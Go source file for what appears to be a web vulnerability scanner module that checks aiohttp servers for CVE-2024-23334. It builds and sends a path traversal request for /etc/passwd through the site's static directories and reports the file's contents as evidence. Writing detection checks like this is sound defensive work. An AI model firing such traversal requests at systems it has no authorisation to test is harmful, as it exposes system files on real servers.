package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(AiohttpStatic{}) }

const ruleAiohttpStatic = "app.aiohttp.cve-2024-23334"

// AiohttpStatic checks aiohttp for CVE-2024-23334 (before 3.9.2): a static
// route added with follow_symlinks=True doesn't keep requests inside its
// directory, so /static/../../etc/passwd reads any file the process can.
// Exploited (ransomware groups, 2024).
//
// On aiohttp (its Server header names it and its version; where that
// doesn't rule it out), for each directory the site's pages load assets
// from (and /static/ when they name none), it requests /etc/passwd
// through ../ segments, sent as written: a passwd line is the finding.
// Reads only. Validated on 3.9.1 and 3.9.2 in test/labs/aiohttp.
type AiohttpStatic struct{}

func (AiohttpStatic) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.aiohttp-static",
		Name: "aiohttp static route path traversal (CVE-2024-23334)",
		Description: "On aiohttp, requests /etc/passwd from the site's static directories through ../ segments: the " +
			"file means a follow_symlinks static route serves any file. Reads only.",
		Phase:         engine.PhaseActive,
		Affects:       []engine.Affected{{Product: "aiohttp", Versions: []string{"<3.9.2"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "python", "traversal", "disclosure"},
		Rules:         []string{ruleAiohttpStatic},
	}
}

func (AiohttpStatic) Run(ctx context.Context, env *engine.Env) error {
	aiohttp := false
	for _, ex := range pages(env) {
		if strings.Contains(ex.Response.Header.Get("Server"), "aiohttp") {
			aiohttp = true
			break
		}
	}
	if !aiohttp {
		return nil
	}
	dirs := staticDirs(env)
	if !contains(dirs, "/static/") {
		dirs = append(dirs, "/static/")
	}
	for _, dir := range dirs {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		p := dir + strings.Repeat("../", 8) + "etc/passwd"
		req, err := rawRequest(ctx, env, http.MethodGet, p, "")
		if err != nil {
			return nil
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			continue
		}
		m := passwdLine.Find(ex.Body)
		if m == nil {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = p
		ev.Highlight = string(m)
		ev.Data = map[string]string{"directory": dir, "shown": "/etc/passwd was served from the static route " + dir}
		env.Emit(finding.Finding{RuleID: ruleAiohttpStatic, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: (&url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host, Path: "/"}).String(),
				Method: http.MethodGet},
			Evidence: ev})
		return nil
	}
	return nil
}

func contains(list []string, s string) bool {
	for _, v := range list {
		if v == s {
			return true
		}
	}
	return false
}
